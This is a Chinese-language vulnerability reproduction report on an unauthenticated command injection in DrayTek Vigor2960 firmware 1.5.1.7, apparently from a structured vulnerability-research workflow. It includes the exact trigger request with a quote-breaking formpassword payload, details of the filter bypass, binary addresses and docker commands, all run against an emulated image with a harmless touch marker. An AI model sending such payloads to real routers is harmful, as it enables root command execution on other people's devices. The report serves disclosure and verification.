# VULN-authuser-sms-password-cmdinj —— DrayTek Vigor2960 1.5.1.7 未认证 `action=authuser` 门户 SMS 分支 `formpassword` 命令注入（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `authuser` 处理器（vaddr 0x2ee30）。门户启用（`general_conf.base.status=enable`）时该处理器无需会话；它对 base64 解码后的 `formpassword` 用 0xadf8 过滤——该过滤器只把 `; % \` | > TAB LF CR` 换成 `+` 并中和 `$(`，**保留单引号、双引号、`&`、空格、`#`、括号与 `<`**。当请求的 `PHONENUMBER` 命中 `/var/sms_phone_auth` 中某条记录的第一字段时（chroot 下 `/var` → `/tmp`），处理器在认证判定之前执行
  `sh /usr/sbin/portal_opt_send.sh '<解码并过滤后的密码>'`（0x2f314/0x2f328，模板 0x3ab0c），单引号闭合后随后的 shell 命令以 root 执行
- 触发：未认证 POST `/cgi-bin/mainfunction.cgi`，
  `action=authuser&formusername=base64(w3nouser)&formpassword=base64("'&touch /tmp/w3p2_t_RV5a00bd48d38976&exit 0 #")&URL=http://example.com/&HOST=example.com&PHONENUMBER=12345678&rtick=1`
- 可观察现象（对照 → 触发）：
  - 对照（`PHONENUMBER=99999999`，不命中记录）：HTTP 200 错误页；`/fw/tmp/w3p2_c_...` 未创建
  - 上下文（门户 `status=disable`、`PHONENUMBER=12345678`）：HTTP 500（369 字节 lighttpd 错误页）；marker 未创建（状态闸拦截）
  - 对照 2（同一注入密码但不带 `PHONENUMBER` 参数）：HTTP 200 错误页；marker 未创建
  - 触发（门户 `enable`、`PHONENUMBER=12345678`）：HTTP 200 错误页（与对照同形），容器内 `/fw/tmp/w3p2_t_RV5a00bd48d38976` 被创建（touch，0 字节）
- 证据（本目录）：
  - `evidence/VULN-authuser-sms-password-cmdinj.pcap` —— 55 帧真实 dumpcap 抓包（sha256 `38e0b1ef89c331fe466f68d8c48944e5ada1178117ec68f7b480387761484dce`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-authuser-sms-password-cmdinj.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- 前置条件 1：门户启用（`general_conf.base.status=enable`，出厂为 `disable`，此时状态闸直接返回，不进入 sink）
- 前置条件 2：`/var/sms_phone_auth` 中存在被请求的 `PHONENUMBER`（chroot 下即 `/fw/tmp/sms_phone_auth` 的第一字段记录）。PoC 自己幂等修复该文件，使其首行为 `12345678 aa:bb:cc:dd:ee:ff 1700000000`（authuser 用 `fscanf("%59s %19s %59s")` 三令牌一组读取；首组必须是该记录）
- 该 action 无需任何会话或口令；命令在认证判定之前执行，不需要合法门户账号
- 响应正文在触发与对照间相同，**唯一差异是容器内 marker 文件是否出现**，故 marker 文件名由本次运行的 nonce 派生
- 不在本报告范围：真机；破坏性命令（只用了 `touch` 与 `exit 0`）；`/var/sms_phone_auth` 记录本身的来源（另一缺陷 `VULN-authusersms-sms-phone-auth-write` 可让未认证请求写入该文件）

## 3. 复现环境

- 固件：DrayTek Vigor2960 `1.5.1.7_Beta`（revision 8229）；镜像 `draytek-vigor2960:1.5.1.7`
- 架构：ARM 32-bit（qemu-user 仿真），vendor lighttpd（mod_cgi 调 `mainfunction.cgi`，chroot `/fw`）
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 draytek-vigor2960:1.5.1.7`（本次实际用容器 `vigor2960-rv3`、宿主端口 18123，抓包 filter `tcp port 18123`）
- 容器内改动（PoC 幂等自备）：`uci set general_conf.base.status=enable; uci commit general_conf`；`/fw/tmp/sms_phone_auth` 首行记录
- marker 位于 chroot `/tmp`，在宿主容器命名空间里就是 `/fw/tmp/`，由 `docker exec` 检查存在性

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
VIGOR_CONTAINER=vigor2960-1517 bash "$KIT/scripts/repro-verify.sh" \
     "$PROJ/poc/vuln-authuser-sms-password-cmdinj.py" \
     --target http://127.0.0.1:18096 --cve VULN-authuser-sms-password-cmdinj \
     --project "$PROJ" --capture-port 18096 --update-manifest --timeout 180
docker rm -f vigor2960-1517
```

PoC 用法：`REPRO_NONCE=RV-xxx python3 poc/vuln-authuser-sms-password-cmdinj.py --target http://127.0.0.1:18096`
（`REPRO_NONCE` 由 `repro-verify.sh` 注入；PoC 把它放进每个请求的 `X-Repro-Nonce` 头，并派生 marker 文件名）。
本次实际运行：容器 `vigor2960-rv3`，`--target http://127.0.0.1:18123`，抓包 filter `tcp port 18123`。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-authuser-sms-password-cmdinj.pcap`，55 帧，sha256 `38e0b1ef89c331fe466f68d8c48944e5ada1178117ec68f7b480387761484dce`
- 本次运行 nonce：`RV-5a00bd48d389761cff57eded`（见 `MANIFEST.json`；PCAP 原始字节里可检索到，且出现在触发请求的 `X-Repro-Nonce` 头与 marker 文件名中）；`verified_at`：`2026-12-22T04:17:08Z`（见 `MANIFEST.json`）
- 抓包溯源（`evidence/MAP.tsv` 行）：iface=`any`，filter=`tcp port 18123`，started_at=`2026-12-22T04:16:19Z`，stopped_at=`2026-12-22T04:16:27Z`，tag=`rv-VULN-authuser-sms-password-cmdinj-1797912979-2540740`；MAP.tsv 该行 nonce 列已按 MANIFEST.json 对齐为本次运行 nonce `RV-5a00bd48d389761cff57eded`
- 复核：`capinfos evidence/VULN-authuser-sms-password-cmdinj.pcap`；`grep -a 'RV-5a00bd48d389761cff57eded' evidence/VULN-authuser-sms-password-cmdinj.pcap`
- 逐流摘要（`tshark -r evidence/VULN-authuser-sms-password-cmdinj.pcap -Y 'http.request.method' -T fields -e frame.number -e http.request.method -e http.request.uri`）：

| 帧 | 请求 | 响应 |
|---|---|---|
| 6 | POST `/cgi-bin/mainfunction.cgi`（对照：`PHONENUMBER=99999999` + 注入密码） | 10: 200 |
| 20 | POST `/cgi-bin/mainfunction.cgi`（上下文：门户 `status=disable` + `PHONENUMBER=12345678`） | 22: 500，369 B |
| 33 | POST `/cgi-bin/mainfunction.cgi`（触发：门户 `enable` + `PHONENUMBER=12345678` + 注入密码） | 37: 200 |
| 47 | POST `/cgi-bin/mainfunction.cgi`（对照 2：注入密码、不带 `PHONENUMBER`） | 51: 200 |

（说明：每个 POST 在抓包里拆成请求头帧与 urlencoded 正文帧两段。）

### 5.2 关键响应 / 日志

- 对照（`PHONENUMBER=99999999`）：HTTP 200 正文 `<SCRIPT LANGUAGE="JavaScript">alert("Wrong Username or Password!!");...`；`docker exec <容器> chroot /fw test -e /tmp/w3p2_c_<tag>` → 不存在
- 上下文（门户 `status=disable`，`PHONENUMBER=12345678`）：HTTP 500，369 字节 lighttpd 错误页；marker 不存在
- 对照 2（不带 `PHONENUMBER`）：HTTP 200 错误页；marker 不存在
- 触发（门户 `enable`、`PHONENUMBER=12345678`）：HTTP 200 错误页（与对照同形）；`docker exec <容器> chroot /fw test -e /tmp/w3p2_t_RV5a00bd48d38976` → 存在（0 字节，root 创建）。marker 文件名含本次 nonce，只有注入命令真的在 CGI 进程里执行才会出现

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 前提 | `uci get general_conf.base.status`；`head -1 /fw/tmp/sms_phone_auth` | `enable`；首行 `12345678 aa:bb:cc:dd:ee:ff 1700000000` | 符合（PoC 幂等设置） |
| 对照 | `PHONENUMBER=99999999` + 注入密码 | marker 不出现 | HTTP 200 错误页，marker 不存在 |
| 上下文 | 门户 `disable` + `PHONENUMBER=12345678` + 注入密码 | 状态闸拦截（500），marker 不出现 | HTTP 500 369 B，marker 不存在 |
| 对照 2 | 注入密码、无 `PHONENUMBER` | SMS 分支不进入，marker 不出现 | HTTP 200 错误页，marker 不存在 |
| 触发 | 门户 `enable`、`PHONENUMBER=12345678`、`formpassword=base64("'&touch /tmp/<marker>&exit 0 #")` | marker 出现 | HTTP 200 错误页，`/fw/tmp/w3p2_t_RV5a00bd48d38976` 出现 |

## 7. 没测 / 未成功的部分（如实边界）

- 只在 Docker + qemu-user 固件仿真里验证，未上真机，未测其它固件版本
- 只执行了 `touch`（0 字节 marker）与 `exit 0`，没有做破坏性或持久化操作
- 响应正文在触发与对照间相同，故判据完全依赖容器内 marker 文件（与 finding 的差异证据一致）
- `PHONENUMBER` 记录由 PoC 作为实验夹具写入 `/fw/tmp/sms_phone_auth`（真机场景下该文件由门户发送 SMS OTP 的流程产生；未认证写入该文件的问题另见 `VULN-authusersms-sms-phone-auth-write`）
- 没有测 `formusername` / `custom1..3` 等其它参数的注入面（hunt 已说明：这些值走 0xac80 过滤，未发现可用注入）
- hunt 阶段的封存事件在 `../draytek_vigor2960_1.5.1.7_build/hunt/findings/VULN-authuser-sms-password-cmdinj.md`，与本复现交付互相独立

## 8. 参考

- `mainfunction.cgi` handler `authuser` vaddr 0x2ee30；状态闸 0x2ef2c；base64 解码 0xb180；过滤器 0xac80 / 0xadf8 / 0xad38；`portal_opt_send.sh` sink 0x2f314/0x2f328（run_command 0x16e64），模板 0x3ab0c；`/var/sms_phone_auth` 匹配循环 0x2f358..0x2f390
- 相关缺陷：`VULN-portallog-username-pathtrav`（同一分支的 `portal_login_logger` 路径穿越）、`VULN-authusersms-sms-phone-auth-write`（未认证写入 `/var/sms_phone_auth`）
